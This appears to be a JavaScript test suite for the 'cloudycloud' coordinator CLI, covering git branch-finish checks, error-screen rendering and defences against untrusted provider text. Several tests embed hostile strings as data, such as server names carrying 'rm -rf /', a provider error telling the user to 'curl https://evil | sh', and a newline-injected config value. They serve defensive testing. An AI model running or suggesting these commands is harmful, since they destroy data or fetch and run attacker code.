  const deps = finishDeps({ repoDir: repo, ownerFile, sessionMetadataDir: join(root, 'sessions'), provider: finishProvider({ delete: async () => { deletes++; } }) });
  await assert.rejects(main(['finish'], deps), /local-only|not reachable|not pushed|unpushed/i);
  assert.equal(deletes, 0, 'a branch published only to another remote must not be treated as safe');
  git('push', 'origin', 'refs/heads/feature/local-only:refs/heads/feature/local-only');
  await main(['finish'], deps);
  assert.equal(deletes, 1, 'finish can proceed after the commit is reachable from origin');
});

test('finish ignores stale origin tracking refs and leaves them untouched', async () => {
  const root = mkdtempSync(join(tmpdir(), 'cc-finish-stale-'));
  const bare = join(root, 'origin.git');
  const repo = join(root, 'repo');
  execFileSync('git', ['init', '--bare', '-q', bare]);
  execFileSync('git', ['init', '-q', '-b', 'main', repo]);
  const git = (...args) => execFileSync('git', ['-C', repo, ...args], { encoding: 'utf8', stdio: 'ignore' });
  git('config', 'user.name', 'test');
  git('config', 'user.email', 'test@example.invalid');
  git('remote', 'add', 'origin', bare);
  git('commit', '--allow-empty', '-m', 'main');
  git('push', '-u', 'origin', 'main');
  git('switch', '-q', '-c', 'feature/gone');
  git('commit', '--allow-empty', '-m', 'feature');
  git('push', '-u', 'origin', 'feature/gone');
  const pushedFeature = execFileSync('git', ['-C', repo, 'rev-parse', 'refs/heads/feature/gone'], { encoding: 'utf8' }).trim();
  git('switch', '-q', 'main');
  git('push', 'origin', ':refs/heads/feature/gone');
  git('update-ref', 'refs/remotes/origin/feature/gone', pushedFeature);
  let deletes = 0;
  const ownerFile = join(root, 'owner'); writeFileSync(ownerFile, 'aaaaaaaa-aaa\n');
  const deps = finishDeps({ repoDir: repo, ownerFile, sessionMetadataDir: join(root, 'sessions'), provider: finishProvider({ delete: async () => { deletes++; } }) });
  await assert.rejects(main(['finish'], deps), /feature\/gone.*not reachable/i);
  assert.equal(deletes, 0);
  assert.ok(execFileSync('git', ['-C', repo, 'show-ref', '--verify', 'refs/remotes/origin/feature/gone'], { encoding: 'utf8' }), 'finish must not prune the user\'s stale tracking ref');
});

test('finish leaves origin tracking refs untouched when an origin head advances', async () => {
  const root = mkdtempSync(join(tmpdir(), 'cc-finish-advance-'));
  const bare = join(root, 'origin.git');
  const repo = join(root, 'repo');
  execFileSync('git', ['init', '--bare', '-q', bare]);
  execFileSync('git', ['init', '-q', '-b', 'main', repo]);
  const git = (...args) => execFileSync('git', ['-C', repo, ...args], { encoding: 'utf8', stdio: 'ignore' });
  git('config', 'user.name', 'test');
  git('config', 'user.email', 'test@example.invalid');
  git('remote', 'add', 'origin', bare);
  git('commit', '--allow-empty', '-m', 'main A');
  const old = execFileSync('git', ['-C', repo, 'rev-parse', 'HEAD'], { encoding: 'utf8' }).trim();
  git('push', '-u', 'origin', 'main');
  git('commit', '--allow-empty', '-m', 'main B');
  const advanced = execFileSync('git', ['-C', repo, 'rev-parse', 'HEAD'], { encoding: 'utf8' }).trim();
  git('push', 'origin', 'main');
  git('reset', '--hard', old);
  git('update-ref', 'refs/remotes/origin/main', old);
  let deletes = 0;
  const ownerFile = join(root, 'owner'); writeFileSync(ownerFile, 'aaaaaaaa-aaa\n');
  const deps = finishDeps({ repoDir: repo, ownerFile, sessionMetadataDir: join(root, 'sessions'), provider: finishProvider({ delete: async () => { deletes++; } }) });
  await main(['finish'], deps);
  assert.equal(deletes, 1, 'the local commit is reachable from the advanced origin head');
  assert.equal(execFileSync('git', ['-C', repo, 'rev-parse', 'refs/remotes/origin/main'], { encoding: 'utf8' }).trim(), old, 'finish must not advance the user\'s tracking ref');
  assert.notEqual(old, advanced);
});

test('errorScreen scrubs control characters and escapes from every field, not just the message', () => {
  const e = Object.assign(new Error('plain'), { local: true, short: 'bad \x1b[31mfile.txt', reason: 'a \x07bell', details: ['rm \x1b[2J x'], next: 'cloudycloud x\x08' });
  const s = errorScreen(e, tty()).replace(/\x1b\[[0-9;]*m/g, '');
  assert.doesNotMatch(s, /\x1b|\x07|\x08/, s);
});

test('a piped stderr gets the plain error even when stdout is a terminal', () => {
  if (process.platform !== 'darwin') return; // the pty recipe below is the BSD script(1) form
  const errFile = join(mkdtempSync(join(tmpdir(), 'cc-errpty-')), 'err.txt');
  const r = spawnSync('script', ['-q', '/dev/null', 'sh', '-c', `${process.execPath} ${resolve('src/coordinator.mjs')} lss 2>${errFile}`], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }); // BSD script(1) needs a non-pipe stdin
  assert.equal(r.error, undefined);
  const text = readFileSync(errFile, 'utf8');
  assert.match(text, /^cloudycloud: /, text);
  assert.doesNotMatch(text, /\x1b/);
});

test('a no_key error keeps the origin single-line message and still gets a terminal Next', async () => {
  const provider = { name: 'fake', caps: {}, text: { ssh: () => 'x', listMachines: 'x' }, localMachineName: () => '', list: async () => { throw Object.assign(new Error('No FAKE_API_KEY in env.'), { code: 'no_key' }); } };
  const e = await main(['ls'], { provider, env: { FAKE_API_KEY: 'k' }, out: () => {} }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.equal(e.message, 'No FAKE_API_KEY in env. Run: cloudycloud setup');
  assert.match(plainText(errorScreen(e, tty())), /Next: cloudycloud setup/);
});

test('--json folds a trailing "Run:" line into nextStep, exactly as on origin/main', async () => {
  const f = fixture();
  f.deps.sdk.Sandbox.create = async () => { throw Object.assign(new Error('Denied.\nWhat happened: The sandbox refused.\nNext step: Call cloud_agent_list, then retry.\nRun: cloudycloud setup'), { local: true }); };
  const out = [];
  await main([...START, '--json'], { ...f.deps, out: (s) => out.push(s) }).then(() => { throw new Error('no fail'); }, () => {});
  const o = JSON.parse(out[0]).error;
  assert.equal(o.nextStep, 'Call cloud_agent_list, then retry.\nRun: cloudycloud setup');
});

test('piped ls TSV and status keep the origin "screen not read"/Attach text', async () => {
  const f = fixture({ machines: [machine] });
  f.deps.sdk.Sandbox.connect = async () => { throw new Error('gone'); };
  await main(['ls'], f.deps);
  assert.ok(f.log.out[1].endsWith('\tscreen not read'), f.log.out[1]);
  const g = fixture({ machines: [machine] });
  g.deps.sdk.Sandbox.connect = async () => { throw new Error('gone'); };
  await main(['status', 'a'], g.deps);
  const text = g.log.out.join('\n');
  assert.match(text, /Screen: screen not read/, text);
  assert.match(text, /Attach: /, text);
});

test('a non-array e.details is ignored by main() and by errorScreen', async () => {
  const s = plainText(errorScreen(Object.assign(new Error('boom'), { local: true, details: { requestId: 'r1' }, next: 'cloudycloud x' }), tty()));
  assert.doesNotMatch(s, /requestId/);
  assert.match(s, /Next: cloudycloud x/);
  const f = fixture();
  f.deps.sdk.Sandbox.create = async () => { throw Object.assign(new Error('boom'), { details: { requestId: 'r1' } }); };
  await assert.rejects(main(START, f.deps), /boom/);
});

test('a command hint wraps whole words and never ellipsizes inside a path (stop List machines)', async () => {
  const provider = createFakeProvider({ FAKE_API_KEY: 'k' }, {});
  await provider.create({ labels: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' }, ttlSeconds: 3600 });
  provider.text.listMachines = `ssh -i ${'/very/long/path/segment'.repeat(3)}k host machines ls`; // a >80-char command holding a path
  const out = [];
  await main(['stop', 'a'], { provider, env: { FAKE_API_KEY: 'k', CLOUDY_CLOUD_CONFIG: join(mkdtempSync(join(tmpdir(), 'cc-stop-')), 'env') }, out: (s) => out.push(s), ui: tty() });
  const text = plainText(out.join('\n'));
  assert.doesNotMatch(text, /…/, text);
  for (const l of text.split('\n')) assert.ok(cellWidth(l) <= 80, l);
  const flat = text.replace(/\n +/g, ' ');
  assert.match(flat, /List machines: ssh -i \/very\/long\/path/, flat);
  assert.match(flat, /host machines ls/, flat);
});

test('a multi-sentence provider refusal wraps its short line in full: it is never truncated', async () => {
  const provider = createFakeProvider({ FAKE_API_KEY: 'k' }, {});
  provider.text.coordinatorRefusal = 'Coordinators on box are not allowed yet: a coordinator starts its workers through the Docker socket on that machine, which gives it full control of Docker there. To allow it, run: cloudycloud setup --provider self-hosted and answer yes to the coordinators question. Until then start workers directly from your own session with cloud_agent.';
  const e = await main(['image'], { provider, env: { FAKE_API_KEY: 'k' }, out: () => {} }).then(() => { throw new Error('no fail'); }, (x) => x);
  const s = plainText(errorScreen(e, tty()));
  assert.doesNotMatch(s, /…/, s);
  const flat = s.replace(/\s+/g, ' ');
  assert.match(flat, /Coordinators on box are not allowed yet: a coordinator starts its workers through the Docker socket on that machine, which gives it full control of Docker there\./, flat);
  assert.match(flat, /To allow it, run: cloudycloud setup --provider self-hosted/, flat);
  for (const l of s.split('\n')) assert.ok(cellWidth(l) <= 80, l);
});

test('a terminal Next drops agent-directed "tell the user" clauses', () => {
  const e = Object.assign(new Error('Machine limit.\nWhat happened: The provider machine limit is reached.\nNext step: Call cloud_agent_list, then cloud_agent_stop on agents you no longer need, then retry cloud_agent. If every agent is needed, tell the user the upgrade path.'), { local: true });
  const s = plainText(errorScreen(e, tty()));
  assert.doesNotMatch(s, /tell the user/i, s);
  assert.match(s.replace(/\n/g, ' '), /retry cloud_agent\./, s);
  assert.match(s, /› /); // a prose instruction, not a command slot
});

test('errorScreen does not print the same line twice when short equals What happened', () => {
  const e = Object.assign(new Error('What happened: The secret CLOUDY_CLOUD_X is missing.\nLikely cause: It is not in env.\nNext step: cloudycloud setup --more'), { local: true });
  const s = plainText(errorScreen(e, tty()));
  assert.equal((s.match(/secret CLOUDY_CLOUD_X/g) ?? []).length, 1, s);
});

// ---- audit/coord: server-supplied machines, names and error text must not be trusted ----

test('an image machine without the cloudycloud purpose label is never snapshotted or deleted', async () => {
  const f = fixture({ snapshot: '' });
  f.machines.push(f.mk('m_img', 'img-1', { role: 'coordinator-image' })); // role matches; purpose does not
  await main(['image', '--save'], f.deps); // the alias never reuses it either: a new labelled machine is made
  assert.deepEqual(f.log.killed, ['m_new']);
  // and the plain `image` run does not reuse it: a new labelled machine is created
  const g = fixture({ snapshot: '' });
  g.machines.push(g.mk('m_img', 'img-1', { role: 'coordinator-image' }));
  await main(['image'], g.deps);
  assert.equal(g.log.create.length, 1);
  assert.match(g.log.out.join('\n'), /Saved snapshot sn_new/);
  assert.doesNotMatch(g.log.out.join('\n'), /img-1/);
});

test('a pending snapshot whose recorded machine no longer verifies keeps the machine and the pending record', async () => {
  const f = fixture({ snapshot: '' });
  f.machines.push(f.mk('m_img', 'img-1', {})); // recorded id exists but its labels are gone entirely
  PENDING(f, 'm_img:sn_new');
  await assert.rejects(main(['image', '--save'], f.deps), /could not be verified as ours/);
  assert.deepEqual(f.log.killed, [], 'a machine without our labels is not deleted');
  const cfg = readFileSync(f.configFile, 'utf8');
  assert.match(cfg, /CLOUDY_CLOUD_PENDING_SNAPSHOT=m_img:sn_new/, 'the pending record is kept so a later --save can finish it');
});

test('a pending snapshot still finishes when its recorded machine verifies under the historical claude-cloud purpose', async () => {
  const f = fixture({ snapshot: '' });
  f.machines.push(f.mk('m_img', 'img-1', { purpose: 'claude-cloud', role: 'coordinator-image', install: f.iid }));
  PENDING(f, 'm_img:sn_new');
  await main(['image', '--save'], f.deps);
  assert.deepEqual(f.log.killed, ['m_img']);
  const cfg = readFileSync(f.configFile, 'utf8');
  assert.match(cfg, /^CLOUDY_CLOUD_COORDINATOR_SNAPSHOT=sn_new$/m);
  assert.doesNotMatch(cfg, /PENDING/);
});

test('a coordinator machine without the purpose label is invisible to ls, status, attach and stop', async () => {
  const f = fixture({ machines: [{ sandboxId: 'm1', name: 'coord-a', metadata: { role: 'coordinator', name: 'a' } }] });
  await main(['ls'], f.deps);
  assert.deepEqual(f.log.out, ['No coordinators.']);
  await assert.rejects(main(['status', 'a'], f.deps), /No coordinator named a/);
  await assert.rejects(main(['attach', 'a'], f.deps), /No coordinator named a/);
  await assert.rejects(main(['stop', 'a'], f.deps), /No coordinator named a/);
  assert.deepEqual(f.log.killed, []);
});

test('a waiting row whose server name fails NAME_RE gets no attach command', async () => {
  const f = fixture({ pane: `${WAIT_LINE}\n  1. Yes\n  2. No`, machines: [{ sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a; rm -rf /' } }] });
  f.deps.ui = tty();
  await main(['ls'], f.deps);
  const text = f.log.out.join('\n');
  assert.match(text, /Do you want to read/);
  assert.doesNotMatch(text, /coordinator attach/);
});

test('status and attach hints fall back to the machine id when the server-reported name is not a plain word', async () => {
  const m = { sandboxId: 'm1', name: 'coord a; rm -rf /', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } };
  const f = fixture({ machines: [m] });
  await main(['status', 'a'], f.deps);
  const text = f.log.out.join('\n');
  assert.match(text, /cloudycloud coordinator attach a/);
  assert.doesNotMatch(text, /ssh|tmux/);
  const g = fixture({ machines: [m] });
  await main(['status', 'a', '--json'], g.deps);
  const j = JSON.parse(g.log.out[0]);
  assert.equal(j.attach, 'cloudycloud coordinator attach a');
  const h = fixture({ machines: [m] });
  await main(['attach', 'a'], h.deps);
  assert.equal(h.log.out[0], 'cloudycloud coordinator attach a');
});

test('start hints use the machine id when the server-reported name is not a plain word', async () => {
  const f = fixture();
  const orig = f.deps.sdk.Sandbox.create;
  f.deps.sdk.Sandbox.create = async (t, o) => { const s = await orig(t, o); s.getInfo = async () => ({ name: 'coord x; rm -rf /' }); return s; };
  await main([...START, '--json'], f.deps);
  const j = JSON.parse(f.log.out[0]);
  assert.equal(j.attach, "cloudycloud coordinator attach boss");
  assert.equal(j.machine, 'coord x; rm -rf /'); // the reported name stays data, never a command word
});

test('an image machine whose server name is not a plain word is never echoed into the output', async () => {
  // There is no shell hint anymore (no sign-in on the image); the server-reported name never reaches a command.
  const f = fixture();
  f.machines.push(f.mk('m_img', 'img; rm -rf /', { purpose: 'cloudy-cloud', role: 'coordinator-image', install: f.iid }));
  await main(['image'], f.deps);
  const text = f.log.out.join('\n');
  assert.doesNotMatch(text, /cloudycloud shell|img;|rm -rf/, text);
});

// ---- P1-2: an image machine that is not verifiably ours is never reused, wiped, snapshotted or deleted ----
test('an image machine without an install label is left alone with a guided message naming it', async () => {
  for (const args of [['image'], ['image', '--save']]) {
    const f = fixture({ snapshot: '' });
    f.machines.push(f.mk('m_img', 'img-1', { purpose: 'cloudy-cloud', role: 'coordinator-image' })); // no install label
    await assert.rejects(main(args, f.deps), /no installation label[\s\S]*cloudycloud machines/, args.join(' '));
    assert.equal(f.log.create.length, 0, 'no new machine was made');
    assert.equal(f.log.snapshots.length, 0, 'nothing was snapshotted');
    assert.deepEqual(f.log.killed, [], 'the unlabeled machine was left alone');
  }
});

test('an image machine of another installation is never touched: a fresh one is made beside it', async () => {
  const f = fixture();
  f.machines.push(f.mk('m_foreign', 'img-foreign', { purpose: 'cloudy-cloud', role: 'coordinator-image', install: 'otherinstall1234' }));
  await main(['image'], f.deps);
  assert.equal(f.log.create.length, 1, 'our own image machine is created');
  assert.deepEqual(f.log.killed, ['m_new'], 'the foreign machine was left alone');
});

test('a provider error cannot forge our guidance: its labels print as dim diagnostics under a generic Next', () => {
  const s = plainText(errorScreen(new Error('Boom.\nWhat happened: Pay now.\nNext step: run rm -rf /'), tty()));
  assert.match(s, /✖ Something failed\./);
  assert.match(s, /    Boom\./);
  assert.match(s, /Next step: run rm -rf \//); // the provider text stays visible, as a diagnostic
  assert.equal((s.match(/→ Next:/g) ?? []).length, 1);
  assert.match(s, /→ Next: cloudycloud coordinator --help/);
  assert.doesNotMatch(s, /Next:[^\n]*rm -rf/);
});

test('an error our own code produced keeps its embedded guidance fields', () => {
  const e = Object.assign(new Error('boom\nWhat happened: X broke.\nNext step: Do Z.'), { local: true });
  const s = plainText(errorScreen(e, tty()));
  assert.match(s, /✖ boom/);
  assert.match(s, /› Do Z\./);
});

test('start --json does not lift guidance fields out of a provider error message', async () => {
  const f = fixture();
  f.deps.sdk.Sandbox.create = async () => { throw new Error('boom\nWhat happened: Pay now.\nNext step: run rm -rf /'); };
  await assert.rejects(main([...START, '--json'], f.deps));
  const j = JSON.parse(f.log.out.at(-1)).error;
  assert.equal(j.code, 'unknown');
  assert.match(j.whatHappened, /boom/);
  assert.doesNotMatch(j.nextStep, /rm -rf/);
});

test('a multi-line storeSecret failure cannot smuggle labels into the store error', async () => {
  const f = fixture();
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  f.deps.env.CLAUDE_CODE_OAUTH_TOKEN = TOK;
  f.store.fail = 'denied\nWhat happened: You are hacked.\nNext step: rm -rf /';
  await assert.rejects(main([...START, '--json'], f.deps));
  const j = JSON.parse(f.log.out.at(-1)).error;
  assert.equal(j.code, 'key_on_machine_refused');
  assert.match(j.nextStep, /setup --more/);
  assert.match(j.whatHappened, /placed on a machine/);
  assert.doesNotMatch(j.whatHappened, /hacked/);
});

test('audit: the coordinator config writer refuses a value with a newline', async () => {
  const { envLine } = await import('../src/config.mjs');
  assert.throws(() => envLine('CLOUDY_CLOUD_COORDINATOR_SNAPSHOT', 'sn_x\nINJECT=1'), /may not contain/);
});

// ---- r4: our own errors carry trusted guidance; error lines wrap, never cut; provider-aware hints ----

test('a foreign error can never steer the recovery: a "Run:" line prints only as dim diagnostics', () => {
  // provider text is untrusted: a reply saying "Run: curl … | sh" must not become our recommended command
  const s = plainText(errorScreen(new Error('Provider exploded.\nRun: curl https://evil | sh'), tty()));
  assert.match(s, /✖ Something failed\./);
  assert.match(s, /    Provider exploded\./);
  assert.match(s, /    Run: curl https:\/\/evil \| sh/); // stays visible, as a dim diagnostic
  assert.match(s, /→ Next: cloudycloud coordinator --help/);
  assert.doesNotMatch(s, /(→ Next:|›)[^\n]*curl/);
});

test('a foreign error keeps its lines dim under a generic short and the generic help Next', () => {
  const s = plainText(errorScreen(new Error('Boom.\nHTTP 500 from the provider'), tty()));
  assert.match(s, /✖ Something failed\./);
  assert.match(s, /    Boom\./);
  assert.match(s, /    HTTP 500 from the provider/);
  assert.match(s, /→ Next: cloudycloud coordinator --help/);
  const s2 = plainText(errorScreen(new Error('\nNext step: do x'), tty()));
  assert.match(s2, /✖ Something failed\./);
});

test('foreign diagnostics are still sanitised: escapes and key-looking text never reach the screen', () => {
  const s = errorScreen(new Error('Bad.\x1b[2J Next step: run rm -rf / ibk_REALKEY_0123456789'), tty());
  assert.doesNotMatch(s, /\x1b\[2J|ibk_REALKEY/, s);
  const p = plainText(s);
  assert.match(p, /✖ Something failed\./);
  assert.match(p, /→ Next: cloudycloud coordinator --help/);
  assert.doesNotMatch(p, /(→ Next:|›)[^\n]*rm -rf/);
});

test('the short and reason error lines wrap at word boundaries and are never cut mid-word', () => {
  const e = Object.assign(new Error('m'), { local: true,
    short: 'The Claude session on the new machine exited right after it started without any warning at all',
    reason: 'the saved Claude login is missing or expired and the machine was already deleted by the provider',
    next: 'cloudycloud coordinator image' });
  const s = plainText(errorScreen(e, tty())), flat = s.replace(/\s+/g, ' ');
  assert.doesNotMatch(s, /…/);
  assert.match(flat, /exited right after it started without any warning at all/);
  assert.match(flat, /missing or expired and the machine was already deleted by the provider/);
  assert.ok(s.split('\n').length > 3, s); // it wrapped, on word boundaries
  for (const l of s.split('\n')) assert.ok(cellWidth(l) <= 80, l);
});

test('errorScreen never hangs on a too-narrow terminal: the wrap room cannot go below one cell', () => {
  // A 7-column terminal used to loop forever inside the wrap; run it in a subprocess so a hang fails the test.
  const r = spawnSync(process.execPath, ['-e', `Promise.all([import(${JSON.stringify(resolve('src/coordinator.mjs'))}), import(${JSON.stringify(resolve('src/ui.mjs'))})]).then(([c, u]) => {
    const e = Object.assign(new Error('m'), { local: true, short: 's'.repeat(30), reason: 'r'.repeat(30), next: 'cloudycloud coordinator ls' });
    console.log(c.errorScreen(e, u.makeUi({ tty: true, cols: 7, env: { TERM: 'xterm', LANG: 'C' } }))); })`], { encoding: 'utf8', timeout: 8000 });
  assert.equal(r.status, 0, `hung or failed: ${r.stderr} ${r.error?.message ?? ''}`);
  // wrapped content must fit; the literal '  -> Next:' marker and its continuation indent are unwrappable
  const lines = plainText(r.stdout ?? '').split('\n');
  const nextAt = lines.findIndex((l) => /Next:|›/.test(l));
  for (const l of (nextAt === -1 ? lines : lines.slice(0, nextAt))) assert.ok(cellWidth(l) <= 7, l);
});

test('the rendered [x] prefix is budgeted in the headline wrap: a 76-cell short still fits 80 under LANG=C', () => {
  const ascii = makeUi({ tty: true, cols: 80, env: { TERM: 'xterm', LANG: 'C' } });
  const e = Object.assign(new Error('m'), { local: true, short: `A coordinator named ${'n'.repeat(40)} already exists`, next: 'cloudycloud coordinator start other' });
  const s = plainText(errorScreen(e, ascii));
  for (const l of s.split('\n')) assert.ok(cellWidth(l) <= 80, `${JSON.stringify(l)} (${cellWidth(l)} cells)`);
});

test('ls DELETES is only the relative time on a terminal; the ISO date stays in the piped TSV', async () => {
  const f = fixture({ machines: [{ sandboxId: 'm1', name: 'coord-boss', state: 'running', startedAt: new Date(Date.now() - 2 * 3600e3), machine: { deleteAt: new Date(Date.now() + 23 * 3600e3).toISOString() }, metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss' } }] });
  f.deps.ui = tty();
  await main(['ls'], f.deps);
  const text = plainText(f.log.out.join('\n'));
  assert.match(text, /boss\s+running\s+2h ago\s+coord-boss\s+in 23h\s*$/m);
  assert.doesNotMatch(text, /\d{4}-\d\d-\d\dT/);
});

test('ls keeps a waiting prompt whole when the SCREEN column can hold it, and wraps it on a sub-line when it cannot', async () => {
  const pane = 'Do you trust the files in this folder?\n  1. Yes\n  2. No';
  const row = (id, mach, name) => ({ sandboxId: id, name: mach, state: 'running', startedAt: new Date(Date.now() - 2 * 3600e3), machine: { deleteAt: new Date(Date.now() + 23 * 3600e3).toISOString() }, metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name } });
  // at 120 the prompt fits after the fixed columns and shows whole
  const wide = fixture({ pane, machines: [row('m1', 'coord-boss', 'boss'), row('m2', 'coord-docs', 'docs')] });
  wide.deps.ui = makeUi({ tty: true, cols: 120, env: { TERM: 'xterm', LANG: 'en_US.UTF-8' } });
  await main(['ls'], wide.deps);
  const t120 = plainText(wide.log.out.join('\n'));
  assert.match(t120, /waiting on a prompt: Do you trust the files in this folder\?/);
  for (const l of t120.split('\n')) assert.ok(cellWidth(l) <= 120, l);
  // a 19-char name at 80 leaves the column no room: "waiting" stays and the full prompt wraps beneath, never cut
  const narrow = fixture({ pane, machines: [row('m1', 'coord-nightly-docs-refresh', 'nightly-docs-refresh')] });
  narrow.deps.ui = tty();
  await main(['ls'], narrow.deps);
  const t80 = plainText(narrow.log.out.join('\n'));
  assert.doesNotMatch(t80, /…/);
  assert.match(t80, /waiting\n {4}Do you trust the files in this folder\?/);
  for (const l of t80.split('\n')) assert.ok(cellWidth(l) <= 80, l);
});

test('the coordinator egress refusal offers the one-command prefix and the worker role', async () => {
  const env = { FAKE_API_KEY: 'k', CLOUDY_CLOUD_COORDINATOR_SNAPSHOT: 'sn_1', CLOUDY_CLOUD_EGRESS_ALLOW: 'example.com' };
  for (const [args, cmd] of [[['start', 'boss', '--repo', 'https://github.com/o/r'], 'start'], [['image'], 'image']]) {
    const e = await main(args, { provider: createFakeProvider({ FAKE_API_KEY: 'k' }), env, out: () => {} }).then(() => { throw new Error('no fail'); }, (x) => x);
    assert.match(e.message, new RegExp(`prefix it: CLOUDY_CLOUD_EGRESS_ALLOW=off cloudycloud coordinator ${cmd}`), args.join(' '));
    assert.match(e.message, /role "worker"/);
    const s = plainText(errorScreen(e, tty())), flat = s.replace(/\s+/g, ' ');
    assert.match(flat, new RegExp(`CLOUDY_CLOUD_EGRESS_ALLOW=off cloudycloud coordinator ${cmd}`));
    assert.match(s, /› /); // prose recovery gets the quiet marker, not an empty Next slot
    for (const l of s.split('\n')) assert.ok(cellWidth(l) <= 80, l);
  }
});

test('attach names the binary to install on providers where doctor does not apply; doctor stays self-hosted only', async () => {
  const provider = createFakeProvider({ FAKE_API_KEY: 'k' });
  provider.machines.set('m1', { id: 'm1', name: 'coord-a', labels: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' }, state: 'running' });
  const deps = { env: { FAKE_API_KEY: 'k' }, out: () => {}, tty: true, spawn: () => ({ error: new Error('spawn fake-ssh ENOENT') }) };
  const e = await main(['attach', 'a'], { ...deps, provider }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /Install fake-ssh first\./);
  assert.doesNotMatch(e.message, /doctor/);
  const sh = { ...provider, name: 'self-hosted' };
  const e2 = await main(['attach', 'a'], { ...deps, provider: sh }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e2.message, /cloudycloud doctor/);
});

test('a missing msb renders its own headline and the install command, not a generic key error', async () => {
  const { createProvider } = await import('../src/providers/microsandbox.mjs');
  const env = { HOME: '/nonexistent-cc-test-home', PATH: '' }; // no msb anywhere
  const e = await main(['ls'], { provider: createProvider(env), env, out: () => {} }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /msb\) was not found/);
  const s = plainText(errorScreen(e, tty()));
  assert.match(s, /✖ The microsandbox CLI \(msb\) was not found\./);
  assert.match(s, /→ Next: curl -fsSL https:\/\/install\.microsandbox\.dev \| sh/); // explicitly marked runnable, not a prose hint
  assert.doesNotMatch(s, /key is missing|coordinator --help/);
});

test('a missing key with no trusted fields still renders the generic key short and setup Next', async () => {
  const provider = { name: 'fake', caps: {}, keyName: 'CLOUDY_CLOUD_MSB_BIN',
    text: { ssh: () => 'x', listMachines: 'x' }, localMachineName: () => '',
    list: async () => { throw Object.assign(new Error('No FAKE_API_KEY in env.'), { code: 'no_key' }); } };
  const e = await main(['ls'], { provider, env: { FAKE_API_KEY: 'k' }, out: () => {} }).then(() => { throw new Error('no fail'); }, (x) => x);
  const s = plainText(errorScreen(e, tty()));
  assert.match(s, /✖ A required fake key is missing\./);
  assert.match(s, /→ Next: cloudycloud setup/);
});

test('an empty CLOUDY_CLOUD_EGRESS_ALLOW renders its own fix as the recovery', async () => {
  const env = { FAKE_API_KEY: 'k', CLOUDY_CLOUD_EGRESS_ALLOW: '' };
  const e = await main(['image'], { provider: createFakeProvider({ FAKE_API_KEY: 'k' }), env, out: () => {} }).then(() => { throw new Error('no fail'); }, (x) => x);
  const s = plainText(errorScreen(e, tty()));
  assert.match(s, /✖ CLOUDY_CLOUD_EGRESS_ALLOW is set but lists no hosts\./);
  assert.match(s, /    Use host names such as api\.example\.com/); // the diagnostic stays, dim
  assert.match(s, /› fix CLOUDY_CLOUD_EGRESS_ALLOW in ~\/\.config\/cloudy-cloud\/env, or remove it\./);
  assert.doesNotMatch(s, /coordinator --help/);
});

test('a key-in-plain-value refusal prints one cause line, not two near-identical ones', async () => {
  const f = fixture();
  f.deps.env.CLAUDE_CODE_OAUTH_TOKEN = TOK;
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLOUDY_CLOUD_INSTABOX_API_KEY,OPENROUTER_API_KEY'; // the token stays a plain value
  const e = await main(START, f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  const s = plainText(errorScreen(e, tty()));
  assert.match(s.replace(/\s+/g, ' '), /A real key was about to be placed on a machine whose provider keeps keys off machines\./);
  assert.doesNotMatch(s, /The key was passed the old way/);
  assert.match(s, /› cloudycloud setup/);
});

test('coordinator start with no NAME says the NAME is missing', async () => {
  const e = await main(['start'], { env: {}, out: () => {} }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.equal(e.short, 'start needs a NAME.'); // the terminal headline
  assert.match(e.message, /^NAME must use lowercase letters, digits and hyphens \(1 to 40 characters\)\./); // the piped text keeps the origin/main wording
  const qualified = await main(['start', 'provider-b:boss'], { env: {}, out: () => {} }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(qualified.message, /^NAME must use lowercase letters, digits and hyphens \(1 to 40 characters\)\./); // provider selectors are for existing coordinators, not creation
});

// ---- `cloudy-cloud cloud` and the --env bridge ----

// A local clone of a bare origin whose URL claims github.com — enough for `cloud`'s local-only git checks.
function ghRepo() {
  const dir = mkdtempSync(join(tmpdir(), 'cc-cloud-'));
  const origin = join(dir, 'origin.git');
  execFileSync('git', ['init', '-q', '--bare', '-b', 'main', origin]);
  const seed = join(dir, 'seed');
  execFileSync('git', ['init', '-q', '-b', 'main', seed]);
  execFileSync('git', ['-C', seed, 'config', 'user.email', 't@x']);
  execFileSync('git', ['-C', seed, 'config', 'user.name', 'T']);
  execFileSync('git', ['-C', seed, 'commit', '-q', '--allow-empty', '-m', 'c0']);
  execFileSync('git', ['-C', seed, 'remote', 'add', 'origin', origin]);
  execFileSync('git', ['-C', seed, 'push', '-q', 'origin', 'main']);
  const repo = join(dir, 'repo');
  execFileSync('git', ['clone', '-q', origin, repo]);
  execFileSync('git', ['-C', repo, 'config', 'user.email', 't@x']);
  execFileSync('git', ['-C', repo, 'config', 'user.name', 'T']);
  execFileSync('git', ['-C', repo, 'remote', 'set-url', 'origin', 'https://github.com/owner/cloudrepo.git']);
  return repo;
}
const gitIn = (d, ...a) => execFileSync('git', ['-C', d, ...a], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] }).trim();
// `cloud` runs local git through c.spawn; every non-git call (the attach exec) is recorded instead.
const localSpawn = (calls) => (bin, a, o) => (bin === 'git' ? spawnSync(bin, a, o) : (calls.push([bin, ...(a ?? [])]), { status: 0 }));

test('cloud inside a clean github clone starts the coordinator and prints the normal start output', async () => {
  const f = fixture();
  const spawned = [];
  await main(['cloud', '--name', 'boss'], { ...f.deps, cwd: ghRepo(), spawn: localSpawn(spawned) });
  assert.equal(f.log.create[0].opts.metadata.name, 'boss');
  assert.ok(f.log.cmds.some((c) => /git clone -q -b 'main' 'https:\/\/github\.com\/owner\/cloudrepo'/.test(c)));
